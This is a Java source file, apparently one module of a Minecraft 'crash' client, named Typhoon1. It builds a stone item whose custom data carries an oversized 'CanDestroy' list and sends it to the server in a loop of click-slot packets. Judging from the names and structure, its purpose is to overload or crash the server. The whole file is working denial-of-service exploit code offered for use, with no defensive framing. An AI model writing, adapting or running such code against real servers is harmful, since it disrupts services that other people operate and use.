package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList; import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
public class Typhoon1 {
    public static void send(int packets, int size, int count) {
        NbtCompound root = new NbtCompound(); NbtList canBreakList = new NbtList();
        for (int i = 0; i < count; i++) {
            for (int j = 0; j < size; j++) canBreakList.add(NbtString.of("minecraft:stone"));
        }
        root.put("CanDestroy", canBreakList);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
    }
}